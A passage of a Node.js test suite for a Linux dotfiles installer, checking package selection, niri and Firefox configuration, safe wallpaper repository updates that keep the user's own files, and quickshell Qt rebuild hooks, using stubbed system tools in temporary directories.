        assert.match(out, /pkg_install cachyos-gaming-meta /, out);
        assert.doesNotMatch(out, /lib32-mesa/);
    }
    assert.doesNotMatch(runMod("gaming", { GPU: "none", PKGS_GAMING: "" }, { ufw: "exit 0" }), /pkg_install (mesa|cachyos-gaming)/);
});

test("codex: on a card not recognised a vulkan-driver (lavapipe) comes before chatgpt-desktop (audit 10 R3#2)", () => {
    const out = runMod("codex", { GPU: "none" }, { codex: "exit 1" });
    assert.match(out, /pkg_install vulkan-swrast chatgpt-desktop/, out);
    assert.match(runMod("codex", { GPU: "amd" }, { codex: "exit 1" }), /pkg_install vulkan-radeon chatgpt-desktop/);
    assert.match(runMod("codex", { GPU: "nvidia" }, { codex: "exit 1" }), /pkg_install chatgpt-desktop/);
});

test("gaming: says how to open the Game HUD; games need no launch option for FPS", () => {
    const out = runMod("gaming", { GPU: "none" }, { ufw: "exit 0" });
    assert.match(out, /Game HUD \(Mod\+Shift\+F12\)/);
    assert.doesNotMatch(out, /SELL_FPS/);
    assert.doesNotMatch(runMod("gaming", { GPU: "none", PKGS_GAMING: "" }, { ufw: "exit 0" }), /Game HUD/);
});

test("gpu: the VRAM profile leaves out what the driver's own profiles already cover (niri in nvidia-utils)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-nvp-"));
    try {
        const pkg = path.join(d, "limit-vram-usage"), ours = path.join(d, "50-ours.json");
        fs.writeFileSync(pkg, '{"rules":[{"pattern":{"op":"or","sub":[{ "feature": "procname", "matches": "firefox" },{ "feature": "procname", "matches": "niri" }]},"profile":"No VidMem Reuse"}]}');
        fs.writeFileSync(ours, '{"rules":[{"pattern":{"feature":"procname","matches":"niri"}}]}');
        const procs = (...f) => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/15-gpu.sh"; nvidia_vram_procs "$@"`, "x", ...f], { encoding: "utf8" }).stdout.trim().split(/\s+/).filter(Boolean);
        assert.deepEqual(procs(ours, ours, pkg), ["qs", "quickshell"]);
        assert.deepEqual(procs(ours, ours), ["niri", "qs", "quickshell"], "our own file doesn't count");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("base: a ~/.zshrc that only sources cachyos-zsh-config (removed with zsh) is moved aside; one with more stays", () => {
    const run = (text, sets = { REMOVE_ZSH: "remove" }) => {
        const h = fs.mkdtempSync(path.join(os.tmpdir(), "hd-zsh-"));
        fs.writeFileSync(path.join(h, ".zshrc"), text);
        const out = runMod("base", sets, {}, { HOME: h });
        fs.rmSync(h, { recursive: true, force: true });
        return out;
    };
    assert.match(run("source /usr/share/cachyos-zsh-config/cachyos-config.zsh\n"), /\[dry-run\] mv \S*\.zshrc/);
    assert.doesNotMatch(run("source /usr/share/cachyos-zsh-config/cachyos-config.zsh\n", {}), /mv \S*\.zshrc/, "zsh kept (default): its .zshrc too");
    assert.doesNotMatch(run("# mine\nsource /usr/share/cachyos-zsh-config/cachyos-config.zsh\nalias ll='ls -l'\n"), /mv \S*\.zshrc/);
});

test("niri: every variable of niri's environment {} also goes to systemd --user / D-Bus activation", () => {
    const misc = fs.readFileSync(path.join(root, "home/.config/niri/cfg/misc.kdl"), "utf8");
    const env = misc.slice(misc.indexOf("environment {"), misc.indexOf("}", misc.indexOf("environment {")));
    const keys = [...env.matchAll(/^\s*([A-Z][A-Z0-9_]+)\s+"/gm)].map(m => m[1]);
    assert.ok(keys.includes("QT_IM_MODULE"));
    const auto = fs.readFileSync(path.join(root, "home/.config/niri/cfg/autostart.kdl"), "utf8");
    const line = auto.split("\n").find(l => l.includes("dbus-update-activation-environment --systemd")) || "";
    for (const k of keys) assert.match(line, new RegExp(`\\b${k}\\b`), k);
});

test("home: the Firefox .desktop copy (GTK_IM_MODULE=wayland) follows the system one (a path unit), and goes with Firefox", () => {
    const h = fs.mkdtempSync(path.join(os.tmpdir(), "hd-fx-"));
    try {
        const r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/30-home.sh"; firefox_im_units`], { encoding: "utf8", env: { ...process.env, HOME: h, DOT_DRY: "0", PATH: "/nonexistent:" + process.env.PATH } });
        const u = path.join(h, ".config/systemd/user");
        const p = fs.readFileSync(path.join(u, "hoangducdt-firefox-im.path"), "utf8"), s = fs.readFileSync(path.join(u, "hoangducdt-firefox-im.service"), "utf8");
        assert.match(p, /^PathChanged=\/usr\/share\/applications\/firefox\.desktop$/m);
        assert.match(s, /^ExecStart=\/bin\/sh %h\/\.local\/share\/hoangducdt-dot\/firefox-im\.sh$/m);
        assert.doesNotMatch(s, /\$/, "no $ for systemd to expand");
        const sh = path.join(h, ".local/share/hoangducdt-dot/firefox-im.sh"), txt = fs.readFileSync(sh, "utf8");
        assert.match(txt, /GTK_IM_MODULE=wayland/);
        assert.match(txt, /rm -f/, "Firefox removed: the copy goes too");
        const fake = path.join(h, "firefox.desktop"); fs.writeFileSync(fake, "[Desktop Entry]\nExec=/usr/lib/firefox/firefox %u\n");
        spawnSync("sh", ["-c", 'sed "s|/usr/share/applications/firefox.desktop|$T_FAKE|" "$T_SH" | sh'], { env: { ...process.env, HOME: h, T_FAKE: fake, T_SH: sh } });
        assert.match(fs.readFileSync(path.join(h, ".local/share/applications/firefox.desktop"), "utf8"), /^Exec=env GTK_IM_MODULE=wayland \/usr\/lib\/firefox\/firefox %u$/m);
        fs.rmSync(fake);
        spawnSync("sh", ["-c", 'sed "s|/usr/share/applications/firefox.desktop|$T_FAKE|" "$T_SH" | sh'], { env: { ...process.env, HOME: h, T_FAKE: fake, T_SH: sh } });
        assert.ok(!fs.existsSync(path.join(h, ".local/share/applications/firefox.desktop")));
        assert.equal(r.status, 0, r.stderr);
    } finally { fs.rmSync(h, { recursive: true, force: true }); }
    assert.match(runMod("home", {}, {}), /systemctl --user enable --now hoangducdt-firefox-im\.path/);
});

test("sell: a pacman hook checks quickshell's Qt after a Qt update; the check compares the built and installed Qt", () => {
    const out = runMod("sell", {}, {});
    assert.match(out, /hoangducdt-quickshell-qt\.hook/);
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-qsqt-"));
    try {
        const bin = path.join(d, "quickshell");
        const chk = (built, inst) => {
            fs.writeFileSync(bin, Buffer.concat([Buffer.from([0x7f, 0x45, 0, 1]), Buffer.from("x\0" + built + "\0Qt\0")]));
            fs.writeFileSync(path.join(d, "pacman"), `#!/bin/sh\necho "qt6-base ${inst}"\n`, { mode: 0o755 });
            return spawnSync("sh", [path.join(root, "scripts/quickshell-qt-check.sh"), bin], { encoding: "utf8", env: { ...process.env, PATH: d + ":" + process.env.PATH } });
        };
        assert.equal(chk("6.12.0", "6.12.0-1.1").stdout, "");
        const r = chk("6.12.0", "6.12.1-1.1");
        assert.match(r.stdout, /6\.12\.0[\s\S]*6\.12\.1/);
        assert.match(r.stdout, /rebuild-quickshell/);
        assert.equal(r.status, 0, "never fails the transaction");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("wallpapers: too little free space → no clone, a warning with the GB; a failed first clone → its folder removed (audit 5 R3#2)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-wpdf-"));
    try {
        const home = path.join(d, "home"), pic = path.join(home, "Pictures"), bin = path.join(d, "bin"), log = path.join(d, "calls"), warn = path.join(d, "warn");
        fs.mkdirSync(home); fs.mkdirSync(bin);
        fs.writeFileSync(path.join(bin, "df"), `#!/bin/sh\necho "Filesystem 1024-blocks Used Available Capacity Mounted on"\necho "/dev/x 100000000 1 $AVAIL 1% /"\n`, { mode: 0o755 });
        fs.writeFileSync(path.join(bin, "git"), `#!/bin/bash\necho "git $*" >> "${log}"\n[ "$1" = clone ] || exit 0\nt="\${@: -1}"; mkdir -p "$t/.git" "$t/anime"; echo x > "$t/anime/a.jpg"\necho "fatal: write error: No space left on device" >&2; exit 128\n`, { mode: 0o755 });
        const go = (avail) => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; WALLPAPER_REPO="https://example.invalid/wp"; . "$T_ROOT/modules/85-wallpapers.sh"; main`],
            { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: home, DOT_DRY: "0", DOT_STATE: path.join(d, "state"), DOT_WARNFILE: warn, AVAIL: String(avail), WALLPAPER_NEED_GB: "40", DOT_LANG: "vi" } });
        let r = go(5 * 1048576);
        assert.equal(r.status, 0, "the module goes on (warn): " + r.stderr);
        assert.ok(!fs.existsSync(log) || !/git clone/.test(fs.readFileSync(log, "utf8")), "never cloned");
        assert.match(fs.readFileSync(warn, "utf8"), /40 GB.*5 GB|5 GB.*40 GB/, fs.readFileSync(warn, "utf8"));
        fs.rmSync(warn);
        r = go(100 * 1048576);
        assert.match(fs.readFileSync(log, "utf8"), /git clone/);
        assert.ok(!fs.existsSync(path.join(pic, ".git")), "no half clone left");
        assert.ok(!fs.existsSync(path.join(pic, "anime")));
        assert.match(r.stderr, /Không tải được hình nền/);
        fs.mkdirSync(pic, { recursive: true }); fs.writeFileSync(path.join(pic, "a.jpg"), "A");
        fs.mkdirSync(path.join(d, "state"), { recursive: true }); fs.writeFileSync(path.join(d, "state/wallpapers.rev"), "1".repeat(40) + "\n");
        fs.writeFileSync(path.join(bin, "git"), `#!/bin/bash\necho "git $*" >> "${log}"\n[ "$1" = ls-remote ] && { printf '%s\\tHEAD\\n' ${"2".repeat(40)}; exit 0; }\nexit 0\n`, { mode: 0o755 });
        fs.writeFileSync(log, ""); fs.rmSync(warn, { force: true });
        r = go(5 * 1048576);
        assert.doesNotMatch(fs.readFileSync(log, "utf8"), /git clone/);
        assert.match(fs.readFileSync(warn, "utf8"), /40 GB/);
        assert.equal(fs.readFileSync(path.join(pic, "a.jpg"), "utf8"), "A");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("wallpapers: no .git kept (half the space); update only when the repo changed; the user's files stay", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-wp-"));
    try {
        const repo = path.join(d, "repo"), home = path.join(d, "home"), pic = path.join(home, "Pictures");
        fs.mkdirSync(path.join(repo, "anime"), { recursive: true }); fs.mkdirSync(home);
        const git = (...a) => spawnSync("git", ["-C", repo, "-c", "user.name=t", "-c", "user.email=t@t", ...a], { encoding: "utf8" });
        git("init", "-q", "-b", "main");
        fs.writeFileSync(path.join(repo, "anime/a.jpg"), "A"); fs.writeFileSync(path.join(repo, "old.jpg"), "O");
        git("add", "-A"); git("commit", "-qm", "1");
        const go = () => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; WALLPAPER_REPO="file://$T_REPO"; . "$T_ROOT/modules/85-wallpapers.sh"; main`], { encoding: "utf8", env: { ...process.env, T_REPO: repo, HOME: home, DOT_DRY: "0", DOT_STATE: path.join(d, "state"), WALLPAPER_NEED_GB: "0" } });
        let r = go();
        assert.equal(r.status, 0, r.stdout + r.stderr);
        assert.equal(fs.readFileSync(path.join(pic, "anime/a.jpg"), "utf8"), "A");
        assert.ok(!fs.existsSync(path.join(pic, ".git")), "no .git");
        fs.writeFileSync(path.join(pic, "mine.png"), "M");
        r = go();
        assert.match(r.stdout, /mới nhất/, r.stdout + r.stderr);
        fs.writeFileSync(path.join(repo, "anime/b.jpg"), "B"); fs.writeFileSync(path.join(repo, "anime/a.jpg"), "A2"); fs.rmSync(path.join(repo, "old.jpg"));
        git("add", "-A"); git("commit", "-qm", "2");
        r = go();
        assert.equal(r.status, 0, r.stdout + r.stderr);
        assert.equal(fs.readFileSync(path.join(pic, "anime/b.jpg"), "utf8"), "B");
        assert.equal(fs.readFileSync(path.join(pic, "anime/a.jpg"), "utf8"), "A2");
        assert.ok(!fs.existsSync(path.join(pic, "old.jpg")), "gone upstream → gone");
        assert.equal(fs.readFileSync(path.join(pic, "mine.png"), "utf8"), "M");
        assert.deepEqual(fs.readdirSync(pic).filter(f => f.startsWith(".")), [], "nothing left over");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("wallpapers: a clone made before (with .git) becomes plain files when it has nothing of the user's", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-wp2-"));
    try {
        const repo = path.join(d, "repo"), home = path.join(d, "home"), pic = path.join(home, "Pictures");
        fs.mkdirSync(repo); fs.mkdirSync(home);
        const git = (dir, ...a) => spawnSync("git", ["-C", dir, "-c", "user.name=t", "-c", "user.email=t@t", ...a], { encoding: "utf8" });
        git(repo, "init", "-q", "-b", "main"); fs.writeFileSync(path.join(repo, "a.jpg"), "A"); git(repo, "add", "-A"); git(repo, "commit", "-qm", "1");
        spawnSync("git", ["clone", "-q", "--depth", "1", "file://" + repo, pic]);
        const go = () => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; WALLPAPER_REPO="file://$T_REPO"; . "$T_ROOT/modules/85-wallpapers.sh"; main`], { encoding: "utf8", env: { ...process.env, T_REPO: repo, HOME: home, DOT_DRY: "0", DOT_STATE: path.join(d, "state"), WALLPAPER_NEED_GB: "0" } });
        let r = go();
        assert.equal(r.status, 0, r.stdout + r.stderr);
        assert.ok(!fs.existsSync(path.join(pic, ".git")));
        assert.equal(fs.readFileSync(path.join(pic, "a.jpg"), "utf8"), "A");
        fs.rmSync(pic, { recursive: true }); fs.rmSync(path.join(d, "state"), { recursive: true });
        spawnSync("git", ["clone", "-q", "--depth", "1", "file://" + repo, pic]);
        fs.writeFileSync(path.join(pic, "a.jpg"), "changed");
        r = go();
        assert.ok(fs.existsSync(path.join(pic, ".git")), r.stdout + r.stderr);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("niri rules: every window rounded by default; games / Windows tools set back to square after it", () => {
    const t = fs.readFileSync(path.join(root, "home/.config/niri/cfg/rules.kdl"), "utf8").replace(/\/\/.*$/gm, "");
    const rules = [...t.matchAll(/window-rule \{([\s\S]*?)\n\}/g)].map(m => m[1]);
    const all = rules.findIndex(r => !/\b(match|exclude)\b/.test(r) && /geometry-corner-radius ([1-9]\d*)/.test(r) && /clip-to-geometry true/.test(r));
    assert.ok(all >= 0, "a rule for every window with a radius > 0");
    const game = rules.findIndex(r => /steam_app_/.test(r) && /geometry-corner-radius 0/.test(r));
    assert.ok(game > all, "the square-corner rules come after it");
});

test("niri layout: the focus ring is thin by default (2 px)", () => {
    const t = fs.readFileSync(path.join(root, "home/.config/niri/cfg/layout.kdl"), "utf8");
    assert.match(t, /focus-ring \{\s*width 2\s*\}/);
});

test("next_step: the id once in the state folder; not in a dry run", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-ns-"));
    try {
        const sh = (code, dry) => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; ${code}`], { encoding: "utf8", env: { ...process.env, HOME: d, XDG_STATE_HOME: "", DOT_DRY: dry ? "1" : "0" } });
        const f = path.join(d, ".local/state/hoangducdt-dot/next-steps");
        sh("next_step gh-login", true);
        assert.ok(!fs.existsSync(f));
        const r = sh("next_step gh-login; next_step ollama-model; next_step gh-login; next_step 'bad id'");
        assert.equal(fs.readFileSync(f, "utf8"), "gh-login\nollama-model\n", r.stderr);
    } finally { fs.rmSync(d, { recursive: true }); }
});

test("wallpapers: an update never overwrites or deletes a picture the user changed or added; untouched ones follow the repo (B1)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-wpb1-"));
    try {
        const repo = path.join(d, "repo"), home = path.join(d, "home"), pic = path.join(home, "Pictures"), state = path.join(d, "state");
        fs.mkdirSync(path.join(repo, "W"), { recursive: true }); fs.mkdirSync(home);
        const git = (...a) => spawnSync("git", ["-C", repo, "-c", "user.name=t", "-c", "user.email=t@t", ...a], { encoding: "utf8" });
        const put = (f, v) => fs.writeFileSync(path.join(repo, f), v);
        const read = f => fs.readFileSync(path.join(pic, f), "utf8");
        git("init", "-q", "-b", "main");
        for (const f of ["a", "b", "d", "e"]) put(`W/${f}.jpg`, f + "1");
        git("add", "-A"); git("commit", "-qm", "1");
        const go = () => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; WALLPAPER_REPO="file://$T_REPO"; . "$T_ROOT/modules/85-wallpapers.sh"; main`], { encoding: "utf8", env: { ...process.env, T_REPO: repo, HOME: home, DOT_DRY: "0", DOT_STATE: state, WALLPAPER_NEED_GB: "0" } });
        let r = go(); assert.equal(r.status, 0, r.stdout + r.stderr);
        fs.writeFileSync(path.join(pic, "W/a.jpg"), "mine-a"); fs.writeFileSync(path.join(pic, "W/b.jpg"), "mine-b"); fs.writeFileSync(path.join(pic, "W/c.jpg"), "mine-c");
        put("W/a.jpg", "a2"); put("W/c.jpg", "c2"); put("W/d.jpg", "d2"); fs.rmSync(path.join(repo, "W/b.jpg")); fs.rmSync(path.join(repo, "W/e.jpg"));
        git("add", "-A"); git("commit", "-qm", "2");
        r = go(); assert.equal(r.status, 0, r.stdout + r.stderr);
        assert.equal(read("W/a.jpg"), "mine-a", "changed by the user: kept");
        assert.equal(read("W/b.jpg"), "mine-b", "changed by the user, gone upstream: kept");
        assert.equal(read("W/c.jpg"), "mine-c", "the user's own with a name the repo now uses: kept");
        assert.equal(read("W/d.jpg"), "d2", "untouched: follows the repo");
        assert.ok(!fs.existsSync(path.join(pic, "W/e.jpg")), "untouched, gone upstream: removed");
        put("W/d.jpg", "d3"); git("add", "-A"); git("commit", "-qm", "3");
        r = go(); assert.equal(r.status, 0, r.stdout + r.stderr);
        assert.equal(read("W/d.jpg"), "d3", "untouched since the last update: follows the repo again");
        assert.equal(read("W/a.jpg"), "mine-a", "still the user's");
        for (const f of ["wallpapers.stamp", "wallpapers.blobs"]) fs.rmSync(path.join(state, f), { force: true });
        put("W/d.jpg", "d4"); put("W/f.jpg", "f3"); git("add", "-A"); git("commit", "-qm", "4");
        r = go(); assert.equal(r.status, 0, r.stdout + r.stderr);
        assert.equal(read("W/d.jpg"), "d3", "an install from before the stamps: a file that differs from the repo is not proven untouched, kept");
        assert.equal(read("W/f.jpg"), "f3", "a new file of the repo arrives");
        assert.equal(read("W/a.jpg"), "mine-a");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("wallpapers: the version mark is swapped in whole, so a power cut never leaves an empty one that stops updates for good", () => {
    const m = fs.readFileSync(path.join(root, "modules/85-wallpapers.sh"), "utf8");
    assert.doesNotMatch(m, /> "(\$rev|\$WP_STATE\/wallpapers\.rev)"/);
    assert.equal(m.match(/wp_mark "/g).length, 2);
    assert.match(m, /^wp_mark\(\) \{ .*> "\$WP_STATE\/wallpapers\.rev\.new" && mv -f -- "\$WP_STATE\/wallpapers\.rev\.new" "\$WP_STATE\/wallpapers\.rev"; \}$/m);
});

function wpSameSize(t, change) {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-wpss-"));
    t.after(() => fs.rmSync(d, { recursive: true, force: true }));
    const repo = path.join(d, "repo"), home = path.join(d, "home"), pic = path.join(home, "Pictures");
    fs.mkdirSync(path.join(repo, "W"), { recursive: true }); fs.mkdirSync(home);
    const git = (...a) => spawnSync("git", ["-C", repo, ...a], { encoding: "utf8", env: { ...process.env, GIT_AUTHOR_NAME: "t", GIT_AUTHOR_EMAIL: "t@t", GIT_COMMITTER_NAME: "t", GIT_COMMITTER_EMAIL: "t@t" } });
    const go = () => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; WALLPAPER_REPO="file://$T_REPO"; . "$T_ROOT/modules/85-wallpapers.sh"; main`], { encoding: "utf8", env: { ...process.env, T_REPO: repo, HOME: home, DOT_DRY: "0", DOT_STATE: path.join(d, "state"), WALLPAPER_NEED_GB: "0" } });
    git("init", "-q", "-b", "main");
    fs.writeFileSync(path.join(repo, "W/a.jpg"), "a1");
    git("add", "-A"); git("commit", "-qm", "1");
    let r = go(); assert.equal(r.status, 0, r.stdout + r.stderr);
    const f = path.join(pic, "W/a.jpg"), st = fs.statSync(f);
    fs.writeFileSync(f, "A!");
    fs.utimesSync(f, st.atime, st.mtime);
    change(repo);
    git("add", "-A"); git("commit", "-qm", "2");
    r = go(); assert.equal(r.status, 0, r.stdout + r.stderr);
    return f;
}
test("wallpapers: a picture the user changed to the same size within the same second is not overwritten by an update (B1, Codex)", t => {
    const f = wpSameSize(t, repo => fs.writeFileSync(path.join(repo, "W/a.jpg"), "a2"));
    assert.equal(fs.readFileSync(f, "utf8"), "A!");
});
test("wallpapers: a picture the user changed to the same size within the same second is not deleted when the repo drops it (B1, Codex)", t => {
    const f = wpSameSize(t, repo => { fs.rmSync(path.join(repo, "W/a.jpg")); fs.writeFileSync(path.join(repo, "W/z.jpg"), "z"); });
    assert.ok(fs.existsSync(f), "deleted");
    assert.equal(fs.readFileSync(f, "utf8"), "A!");
});

test("wallpapers: an update whose copy fails is tried again next time (the new commit noted only once in), the download removed, a warning kept (audit 3 R1#3)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-wp3-"));
    try {
        const repo = path.join(d, "repo"), home = path.join(d, "home"), pic = path.join(home, "Pictures"), bin = path.join(d, "bin"), warn = path.join(d, "warn");
        fs.mkdirSync(repo); fs.mkdirSync(home); fs.mkdirSync(bin);
        const git = (...a) => spawnSync("git", ["-C", repo, "-c", "user.name=t", "-c", "user.email=t@t", ...a], { encoding: "utf8" });
        git("init", "-q", "-b", "main"); fs.writeFileSync(path.join(repo, "a.jpg"), "A"); git("add", "-A"); git("commit", "-qm", "1");
        const go = (extraPath) => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; WALLPAPER_REPO="file://$T_REPO"; . "$T_ROOT/modules/85-wallpapers.sh"; main`], { encoding: "utf8", env: { ...process.env, T_REPO: repo, PATH: (extraPath ? bin + ":" : "") + process.env.PATH, HOME: home, DOT_DRY: "0", DOT_STATE: path.join(d, "state"), DOT_WARNFILE: warn, WALLPAPER_NEED_GB: "0" } });
        assert.equal(go().status, 0);
        fs.writeFileSync(path.join(repo, "b.jpg"), "B"); git("add", "-A"); git("commit", "-qm", "2");
        fs.writeFileSync(path.join(bin, "cp"), '#!/bin/sh\ncase "$*" in *-al*) exit 1 ;; esac\nexec /usr/bin/cp "$@"\n', { mode: 0o755 });
        let r = go(true);
        assert.equal(r.status, 0, r.stdout + r.stderr);
        assert.ok(!fs.existsSync(path.join(pic, "b.jpg")));
        assert.ok(!fs.existsSync(path.join(pic, ".wallpapers.part")), "the download is not left behind");
        assert.ok(fs.existsSync(warn) && fs.readFileSync(warn, "utf8").length > 0, "a warning the summary shows");
        r = go();
        assert.doesNotMatch(r.stdout, /mới nhất/, "not 'up to date': the copy never went in");
        assert.equal(fs.readFileSync(path.join(pic, "b.jpg"), "utf8"), "B");
        assert.match(go().stdout, /mới nhất/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("sell --update: optional groups added to the shell since the last install are installed; the ones known before are left as the user has them (audit 3 R3#5)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-sellg-"));
    try {
        const sell = path.join(d, "sell"), up = path.join(d, "up"), state = path.join(d, "state"), log = path.join(d, "args.log");
        fs.mkdirSync(path.join(up, "scripts"), { recursive: true });
        const g = (cwd, ...a) => spawnSync("git", ["-C", cwd, "-c", "user.name=t", "-c", "user.email=t@t", ...a], { encoding: "utf8" });
        const inst = groups => { fs.writeFileSync(path.join(up, "scripts/install.sh"), `[ "$1" = --list ] && { printf '${groups.map(x => x + "\\t1\\td").join("\\n")}\\n'; exit 0; }\necho "$*" >> "${log}"\n`); g(up, "add", "-A"); g(up, "commit", "-qm", groups.join(" ")); };
        g(d, "init", "-q", "-b", "main", up); fs.writeFileSync(path.join(up, "scripts/link.sh"), ":\n"); inst(["record", "input", "fingerprint", "onedrive"]); g(d, "clone", "-q", up, sell);
        const bin = path.join(d, "bin"); fs.mkdirSync(bin); fs.writeFileSync(path.join(bin, "sudo"), '#!/bin/sh\nexec "$@"\n', { mode: 0o755 });
        fs.mkdirSync(path.join(d, "run"));
        const go = env => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/20-sell.sh"; quickshell_qt_hook() { :; }; main`], { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: d, SELL_DIR: sell, SELL_REPO: up, SELL_REF: "", DOT_REPO: path.join(d, "nogit"), DOT_SEAL_BASE: path.join(d, "run"), DOT_STATE: state, DOT_DRY: "0", ...env } });
        let r = go({});
        assert.equal(r.status, 0, r.stdout + r.stderr);
        inst(["record", "input", "fingerprint", "onedrive", "codes"]);
        r = go({ DOT_UPDATE: "1" });
        assert.equal(r.status, 0, r.stdout + r.stderr);
        r = go({ DOT_UPDATE: "1" });
        const calls = fs.readFileSync(log, "utf8").trim().split("\n");
        assert.match(calls[0], /--groups record,input(\s|$)/, "fprintd only with a reader (audit 8 R3-L3); OneDrive only when picked");
        assert.match(calls[1], /--groups codes(\s|$)/);
        assert.match(calls[2], /--groups none/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("sell: the shell groups that stay opt-in (cliphist for old history only, the experimental loginmanager) are never picked by themselves, neither on a fresh install nor as new groups on --update", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-sello-"));
    try {
        const sell = path.join(d, "sell"), up = path.join(d, "up"), state = path.join(d, "state"), log = path.join(d, "args.log");
        fs.mkdirSync(path.join(up, "scripts"), { recursive: true });
        const g = (cwd, ...a) => spawnSync("git", ["-C", cwd, "-c", "user.name=t", "-c", "user.email=t@t", ...a], { encoding: "utf8" });
        const inst = groups => { fs.writeFileSync(path.join(up, "scripts/install.sh"), `[ "$1" = --list ] && { printf '${groups.map(x => x + "\\t1\\td").join("\\n")}\\n'; exit 0; }\necho "$*" >> "${log}"\n`); g(up, "add", "-A"); g(up, "commit", "-qm", groups.join(" ")); };
        g(d, "init", "-q", "-b", "main", up); fs.writeFileSync(path.join(up, "scripts/link.sh"), ":\n"); inst(["record", "cliphist", "loginmanager", "input"]); g(d, "clone", "-q", up, sell);
        const bin = path.join(d, "bin"); fs.mkdirSync(bin); fs.writeFileSync(path.join(bin, "sudo"), '#!/bin/sh\nexec "$@"\n', { mode: 0o755 });
        fs.mkdirSync(path.join(d, "run"));
        const go = env => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/20-sell.sh"; quickshell_qt_hook() { :; }; main`], { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: d, SELL_DIR: sell, SELL_REPO: up, SELL_REF: "", DOT_REPO: path.join(d, "nogit"), DOT_SEAL_BASE: path.join(d, "run"), DOT_STATE: state, DOT_DRY: "0", ...env } });
        let r = go({});
        assert.equal(r.status, 0, r.stdout + r.stderr);
        fs.writeFileSync(path.join(state, "sell-groups"), "record\ninput\n");
        inst(["record", "cliphist", "loginmanager", "input", "pdf"]);
        r = go({ DOT_UPDATE: "1" });
        assert.equal(r.status, 0, r.stdout + r.stderr);
        const calls = fs.readFileSync(log, "utf8").trim().split("\n");
        assert.match(calls[0], /--groups record,input(\s|$)/);
        assert.match(calls[1], /--groups pdf(\s|$)/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("sell: the background rebuild already running (a oneshot is \"activating\" while it runs) → no second one at install time (audit 5 R3#12)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-qsqt3-"));
    try {
        const qs = path.join(d, "quickshell"), ran = path.join(d, "ran"), rb = path.join(d, "rebuild.sh");
        fs.writeFileSync(qs, Buffer.concat([Buffer.from([0x7f, 0x45, 0, 1]), Buffer.from("x\0" + "6.12.0" + "\0Qt\0")]));
        fs.writeFileSync(path.join(d, "pacman"), '#!/bin/sh\necho "qt6-base 6.12.1-1.1"\n', { mode: 0o755 });
        fs.writeFileSync(path.join(d, "systemctl"), '#!/bin/sh\ncase "$*" in *is-active*) echo activating; exit 3 ;; *show*ActiveState*) echo activating ;; esac\n', { mode: 0o755 });
        fs.writeFileSync(rb, `touch "${ran}"\n`);
        const r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/20-sell.sh"; root_write() { cat > /dev/null; }; as_root() { :; }; qs_rebuild_now() { bash "$DOT_QS_REBUILD"; }; quickshell_qt_hook`], { encoding: "utf8", env: { ...process.env, PATH: d + ":" + process.env.PATH, DOT: root, SELL_QS_BIN: qs, DOT_QS_REBUILD: rb, DOT_DRY: "0", XDG_STATE_HOME: path.join(d, "state") } });
        assert.equal(r.status, 0, r.stderr);
        assert.match(r.stdout, /đang được build lại ở nền/);
        assert.ok(!fs.existsSync(ran), "no second rebuild");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("sell: quickshell built on another Qt at install time → rebuilt then and there (a clean install leaves nothing to fix); only a failed rebuild is said (summary + the step the shell shows) (audit 3 R3#7)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-qsqt2-"));
    try {
        const qs = path.join(d, "quickshell"), warn = path.join(d, "warn"), state = path.join(d, "state"), rb = path.join(d, "rebuild.sh");
        const built = v => fs.writeFileSync(qs, Buffer.concat([Buffer.from([0x7f, 0x45, 0, 1]), Buffer.from("x\0" + v + "\0Qt\0")]));
        fs.writeFileSync(path.join(d, "pacman"), '#!/bin/sh\necho "qt6-base 6.12.1-1.1"\n', { mode: 0o755 });
        const go = () => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/20-sell.sh"; root_write() { cat > /dev/null; }; as_root() { :; }; qs_rebuild_now() { bash "$DOT_QS_REBUILD"; }; quickshell_qt_hook`], { encoding: "utf8", env: { ...process.env, PATH: d + ":" + process.env.PATH, DOT: root, SELL_QS_BIN: qs, DOT_QS_REBUILD: rb, DOT_DRY: "0", DOT_WARNFILE: warn, XDG_STATE_HOME: state } });
